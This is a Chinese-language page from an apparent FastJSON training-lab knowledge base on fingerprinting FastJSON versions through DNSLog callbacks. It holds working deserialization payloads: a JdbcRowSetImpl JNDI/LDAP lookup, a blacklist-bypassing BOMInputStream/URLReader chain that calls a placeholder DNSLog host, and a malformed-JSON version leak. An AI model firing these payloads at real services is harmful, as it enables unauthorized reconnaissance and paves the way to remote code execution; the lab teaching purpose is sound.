---
id: detect-dnslog
title: DNSLOG 版本探测矩阵（对照知识库）
category: FastJSON 版本检测
navLabel: Dnslog 探版本
navOrder: 3
learnOrder: 4
difficulty: 入门
affected: 原始场景
scenario: detect-dnslog
businessEndpoint: /api/parse
businessField: prefs
summary: 对照知识库"FastJson版本检测 / Dnslog"段落：不是只看单个 DNS 请求，而是发送不同版本区间的 Payload，并根据不同前缀是否产生 DNS 回连来辅助判断版本。**注意：payload 随版本变化**——1.2.47 起 URL/InetAddress/JdbcRowSetImpl 被黑名单拦截，需用 BOMInputStream 链；1.2.83 起 commons-io 全系被拦，改用异常回显。完整实测矩阵见 dnslog-version-matrix。把 YOUR-DNSL
source: 1.0.0
versions: all
---

# DNSLOG 版本探测矩阵（对照知识库）

## 概述
对照知识库“FastJson版本检测 / Dnslog”段落：不是只看单个 DNS 请求，而是发送不同版本区间的 Payload，并根据 aaa/bbb/ccc/ddd 等不同前缀是否产生 DNS 回连来辅助判断版本。把 YOUR-DNSLOG-DOMAIN 替换为 Burp Collaborator 或 DNSLog 根域名。

## 场景信息
- 来源：Fastjson全版本检测及利用-Poc.md / Dnslog
- 判断方式：不同前缀 DNS 命中矩阵
- 当前实测：1.2.68 命中 BOMInputStream 链（见 dnslog-version-matrix）

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）

> 原 1.0.0 版本此处 JSON 有语法错误（缺 `}`、`"address":,` 残缺），已修正为可解析形式。
> 按版本选 gadget 的完整矩阵见 `dnslog-version-matrix`。

1.2.24（无黑名单，用 JdbcRowSetImpl 走 LDAP）：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://aaa.YOUR-DNSLOG-DOMAIN/x","autoCommit":true}
```

> 实测：`java.net.URL` 在 1.2.24 只完成解析（`parsedType=java.net.URL`），
> **不会**自动发起连接；必须靠 `JdbcRowSetImpl` 的 `autoCommit` setter 触发 lookup。

1.2.47 / 1.2.68 / 1.2.80（绕黑名单，通用）：

```json
{
  "x": {
    "@type": "java.lang.AutoCloseable",
    "@type": "org.apache.commons.io.input.BOMInputStream",
    "delegate": {
      "@type": "org.apache.commons.io.input.ReaderInputStream",
      "reader": {
        "@type": "jdk.nashorn.api.scripting.URLReader",
        "url": "http://bbb.YOUR-DNSLOG-DOMAIN/"
      },
      "charsetName": "UTF-8",
      "bufferSize": 1024
    },
    "boms": [
      {
        "@type": "org.apache.commons.io.ByteOrderMark",
        "charsetName": "UTF-8",
        "bytes": [70]
      }
    ]
  }
}
```

1.2.83：上述链均被黑名单拦截，改用异常回显法：

```json
{"@type":"java.lang.AutoCloseable"
```

（故意缺最后一个 `}`，异常消息中会回显 `fastjson-version`）

## 说明
本篇由 1.0.0 原项目场景「DNSLOG 版本探测矩阵（对照知识库）」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`detect-dnslog`
- 默认端点：`/api/parse`
